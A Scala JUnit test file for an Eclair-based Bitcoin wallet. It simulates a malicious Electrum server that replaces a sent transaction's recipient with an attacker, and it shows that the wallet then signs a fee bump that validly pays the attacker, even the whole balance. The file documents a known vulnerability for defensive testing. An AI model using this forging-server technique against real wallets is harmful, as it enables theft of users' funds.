package fr.acinq.eclair

import akka.actor.{Actor, ActorRef, ActorSystem, Props}
import fr.acinq.bitcoin.DeterministicWallet.{derivePublicKey, generate}
import fr.acinq.bitcoin._
import fr.acinq.eclair.blockchain.EclairWallet
import fr.acinq.eclair.blockchain.bitcoind.rpc.{JsonRPCRequest, JsonRPCResponse}
import fr.acinq.eclair.blockchain.electrum.ElectrumClient._
import fr.acinq.eclair.blockchain.electrum.ElectrumWallet.TransactionReceived
import fr.acinq.eclair.blockchain.electrum._
import fr.acinq.eclair.blockchain.electrum.db.{CompleteChainWalletInfo, HeaderDb, SigningWallet, WalletDb}
import fr.acinq.eclair.blockchain.fee.FeeratePerKw
import org.json4s.JsonAST._
import org.junit.Assert.{assertEquals, assertFalse, assertTrue}
import org.junit.Test
import scodec.bits.ByteVector

import java.util.concurrent.{LinkedBlockingQueue, TimeUnit}
import scala.concurrent.duration._
import scala.concurrent.{Await, Future}
import scala.util.Try

// An Electrum server gets a tx which a user sends, keeps it, and lists a tx of its own instead. That tx spends the same coins, but pays to
// an attacker. Its signature is not valid, so it can never be confirmed, but a fee bump of it is signed by a wallet and can be.
// This was used against users of Electrum: https://github.com/spesmilo/electrum/security/advisories/GHSA-6jp4-8v48-cc5v
class ForgedTxSpec {
  val regtestHash: ByteVector32 = Block.RegtestGenesisBlock.hash
  val ewt: ElectrumWalletType = ElectrumWalletType.makeSigningType(EclairWallet.BIP84, generate(ByteVector.fill(32)(7)), regtestHash)

  val recipient: ByteVector = Script.write(Script.pay2wpkh(Crypto.PrivateKey(ByteVector32(ByteVector.fill(32)(1))).publicKey))
  val attacker: ByteVector = Script.write(Script.pay2wpkh(Crypto.PrivateKey(ByteVector32(ByteVector.fill(32)(2))).publicKey))

  val normalRate: FeeratePerKw = FeeratePerKw(Satoshi(2500L))
  val bumpedRate: FeeratePerKw = FeeratePerKw(Satoshi(5000L))

  // Coins of a user: a confirmed tx which pays to the first address of a wallet
  val walletScript: ByteVector = ewt.writePublicKeyScriptHash(derivePublicKey(ewt.accountMaster, 0L).publicKey)
  val fundingTx: Transaction = Transaction(version = 2, txIn = TxIn(OutPoint(ByteVector32.One, 0), ByteVector.empty, 0L) :: Nil, txOut = TxOut(Satoshi(200000L), walletScript) :: Nil, lockTime = 0L)

  // Regtest proof of work is easy, about two tries for each header
  def mine(parent: BlockHeader, merkleRoot: ByteVector32): BlockHeader = {
    val template = BlockHeader(version = 4, hashPreviousBlock = parent.hash, hashMerkleRoot = merkleRoot, time = parent.time + 600L, bits = parent.bits, nonce = 0)
    Iterator.from(0).map(nonce => template.copy(nonce = nonce)).find(BlockHeader.checkProofOfWork).get
  }

  // A funding tx is the only tx of a block at height 1, so its hash is a merkle root of that block
  val header1: BlockHeader = mine(Block.RegtestGenesisBlock.header, fundingTx.hash)
  val chain: Blockchain = Blockchain.addHeaders(Blockchain.fromGenesisBlock(regtestHash, Block.RegtestGenesisBlock.header), 1, header1 :: Nil)

  // What a server does with a tx which a user sends
  type OnBroadcast = Transaction => Transaction
  val listAsIs: OnBroadcast = identity

  // Everything stays as it was in a tx of a user, including a signature, except that a recipient is replaced
  val replaceRecipient: OnBroadcast = tx => tx.copy(txOut = tx.txOut.map {
    case out if out.publicKeyScript == recipient => out.copy(publicKeyScript = attacker)
    case out => out
  })

  // Its answers are JSON of Electrum protocol which is read by an app itself, so all checks which an app does there are done here too
  class Server(onBroadcast: OnBroadcast) extends Actor {
    var listed: Vector[(Transaction, Int)] = Vector(fundingTx -> 1)
    var subscriptions: Map[ByteVector32, ActorRef] = Map.empty

    def history(scriptHash: ByteVector32): Vector[(Transaction, Int)] = {
      val outputs = for ((tx, _) <- listed; (out, idx) <- tx.txOut.zipWithIndex if computeScriptHash(out.publicKeyScript) == scriptHash) yield OutPoint(tx, idx)
      listed.filter { case (tx, _) => outputs.exists(_.txid == tx.txid) || tx.txIn.exists(outputs contains _.outPoint) }
    }

    def status(scriptHash: ByteVector32): JValue = history(scriptHash).map { case (tx, height) => s"${tx.txid.toHex}:$height:" }.mkString match {
      case items if items.nonEmpty => JString(Crypto.sha256(ByteVector view items.getBytes).toHex)
      case _ => JNull
    }

    def result(request: JsonRPCRequest): JValue = (request.method, request.params.map(_.toString)) match {
      case ("blockchain.scripthash.subscribe", Seq(scriptHash)) => status(ByteVector32 fromValidHex scriptHash)
      case ("blockchain.transaction.get", Seq(txid)) => JString(listed.collectFirst { case (tx, _) if tx.txid.toHex == txid => tx }.get.toString)
      case ("blockchain.transaction.get_merkle", Seq(_, height)) => JObject("merkle" -> JArray(Nil), "block_height" -> JInt(height.toInt), "pos" -> JInt(0))
      case ("blockchain.scripthash.get_history", Seq(scriptHash)) =>
        val items = for ((tx, height) <- history(ByteVector32 fromValidHex scriptHash)) yield JObject("tx_hash" -> JString(tx.txid.toHex), "height" -> JInt(height))
        JArray(items.toList)
      case ("blockchain.transaction.broadcast", Seq(hex)) =>
        // A user is always told that a tx is sent
        JString(Transaction.read(hex).txid.toHex)
    }

    def respond(request: Request): Response = parseJsonResponse(request, JsonRPCResponse(result(makeRequest(request, "0")), None, "0"))

    def receive: Receive = {
      case _: AddStatusListener => ()

      case request: ScriptHashSubscription =>
        subscriptions += request.scriptHash -> request.actor
        sender ! respond(request)

      case request @ BroadcastTransaction(tx) =>
        broadcasted put tx
        sender ! respond(request)

        val before = subscriptions.keySet.map(scriptHash => scriptHash -> status(scriptHash)).toMap
        // Only one of txs which spend the same coins can be in mempool, so the last one replaces the others
        val tx1 = onBroadcast(tx)
        listed = listed.filterNot { case (other, _) => other.txIn.map(_.outPoint).exists(tx1.txIn.map(_.outPoint).contains) } :+ (tx1 -> 0)
        for ((scriptHash, subscriber) <- subscriptions if before(scriptHash) != status(scriptHash)) subscriber ! respond(ScriptHashSubscription(scriptHash, subscriber))

      case request: Request => sender ! respond(request)
    }
  }

  val broadcasted = new LinkedBlockingQueue[Transaction]
  val received = new LinkedBlockingQueue[TransactionReceived]

  object NoHeaders extends HeaderDb {
    def addHeaders(headers: Seq[BlockHeader], startHeight: Int): Unit = ()
    def getHeader(height: Int): Option[BlockHeader] = None
    def getHeader(blockHash: ByteVector32): Option[HeightAndHeader] = None
    def getHeaders(startHeight: Int, maxCount: Int): Seq[BlockHeader] = Nil
    def getTip: Option[HeightAndHeader] = None
    def removeAllHeaders: Unit = ()
  }

  object NoWallets extends WalletDb {
    def remove(pub: Crypto.PublicKey): Unit = ()
    def addChainWallet(info: CompleteChainWalletInfo, data: ByteVector, pub: Crypto.PublicKey): Unit = ()
    def persist(data: PersistentData, lastBalance: Satoshi, pub: Crypto.PublicKey): Unit = ()
    def updateLabel(label: String, pub: Crypto.PublicKey): Unit = ()
    def listWallets: Iterable[CompleteChainWalletInfo] = Nil
  }

  def await[T](future: Future[T]): T = Await.result(future, 10.seconds)

  def nextReceived: TransactionReceived = received.poll(10, TimeUnit.SECONDS)

  // A wallet as an app has it, connected to a given server, once it has seen coins of a user
  def withWallet(onBroadcast: OnBroadcast)(test: ElectrumEclairWallet => Unit): Unit = {
    val system = ActorSystem("forged-tx-test")

    try {
      system.eventStream.subscribe(system.actorOf(Props(new Actor { def receive: Receive = { case event: TransactionReceived => received put event } })), classOf[TransactionReceived])
      val chainSync = system.actorOf(Props(new Actor { def receive: Receive = { case _ => () } }))
      val server = system.actorOf(Props(new Server(onBroadcast)))

      val params = WalletParameters(NoHeaders, NoWallets, txDb = null, dustLimit = Satoshi(546L))
      val walletRef = system.actorOf(Props(new ElectrumWallet(server, chainSync, params, ewt)))
      val info = CompleteChainWalletInfo(SigningWallet(EclairWallet.BIP84, isRemovable = false), ByteVector.empty, Satoshi(0L), label = "test", isCoinControlOn = false)
      val wallet = ElectrumEclairWallet(walletRef, ewt, info)

      walletRef ! params.emptyPersistentDataBytes
      walletRef ! chain
      assertEquals(fundingTx, nextReceived.tx)
      assertEquals(Satoshi(200000L), await(wallet.getData).data.balance)
      test(wallet)
    } finally {
      system.shutdown()
      system.awaitTermination(10.seconds)
    }
  }

  def send(wallet: ElectrumEclairWallet, amount: Satoshi): Transaction = {
    val tx = await(wallet.makeTx(recipient, amount, Map.empty, normalRate)).tx
    assertTrue(await(wallet broadcast tx))
    assertEquals(tx, broadcasted.poll(10, TimeUnit.SECONDS))
    assertTrue(isValid(tx))
    tx
  }

  def isValid(tx: Transaction): Boolean = Try(Transaction.correctlySpends(tx, fundingTx :: Nil, ScriptFlags.STANDARD_SCRIPT_VERIFY_FLAGS)).isSuccess

  def paidTo(script: ByteVector, tx: Transaction): Satoshi = tx.txOut.filter(_.publicKeyScript == script).map(_.amount).sum

  // The same conditions which HubActivity has for a button to boost a tx: it is an outgoing one, it signals RBF, it is neither confirmed nor double-spent
  def canBeBoosted(wallet: ElectrumEclairWallet, event: TransactionReceived): Boolean = {
    val check = await(wallet doubleSpent event.tx)
    val signalsRBF = event.tx.txIn.forall(_.sequence <= EclairWallet.OPT_IN_FULL_RBF)
    event.sent > event.received + event.feeOpt.get && signalsRBF && check.depth < 1 && !check.isDoubleSpent
  }

  // What happens once a user boosts a tx, returns a tx which a server gets
  def boost(wallet: ElectrumEclairWallet, tx: Transaction): Transaction = {
    val bumped = await(wallet.makeRBFBump(tx, bumpedRate)).result.right.get.tx
    assertTrue(await(wallet broadcast bumped))
    assertEquals(bumped, broadcasted.poll(10, TimeUnit.SECONDS))
    bumped
  }

  @Test
  def boostedTxPaysToRecipient: Unit = withWallet(listAsIs) { wallet =>
    val sent = send(wallet, Satoshi(150000L))
    val event = nextReceived
    assertEquals(sent, event.tx)
    assertTrue(canBeBoosted(wallet, event))

    val bumped = boost(wallet, event.tx)
    assertTrue(isValid(bumped))
    assertEquals(Satoshi(150000L), paidTo(recipient, bumped))
  }

  // Two tests below show a bug: a wallet takes a forged tx as its own one, and pays to an attacker once a user boosts it

  @Test
  def boostedForgedTxPaysToAttacker: Unit = withWallet(replaceRecipient) { wallet =>
    val sent = send(wallet, Satoshi(150000L))
    val event = nextReceived

    // A user sees a payment which looks the same as the one just sent
    assertEquals(replaceRecipient(sent), event.tx)
    assertEquals(Satoshi(150000L), event.sent - event.received - event.feeOpt.get)
    assertFalse(isValid(event.tx))
    assertTrue(canBeBoosted(wallet, event))

    // An attacker could do nothing with a forged tx, but this one is valid
    val bumped = boost(wallet, event.tx)
    assertTrue(isValid(bumped))
    assertEquals(Satoshi(150000L), paidTo(attacker, bumped))
    assertEquals(Satoshi(0L), paidTo(recipient, bumped))
  }

  @Test
  def boostedForgedTxGivesWholeBalanceToAttacker: Unit = withWallet(replaceRecipient) { wallet =>
    val sent = send(wallet, Satoshi(200000L))
    val event = nextReceived
    assertEquals(replaceRecipient(sent), event.tx)
    assertFalse(isValid(event.tx))
    assertTrue(canBeBoosted(wallet, event))

    val bumped = boost(wallet, event.tx)
    assertTrue(isValid(bumped))
    assertEquals(1, bumped.txOut.size)
    assertTrue(paidTo(attacker, bumped) > Satoshi(195000L))
  }
}
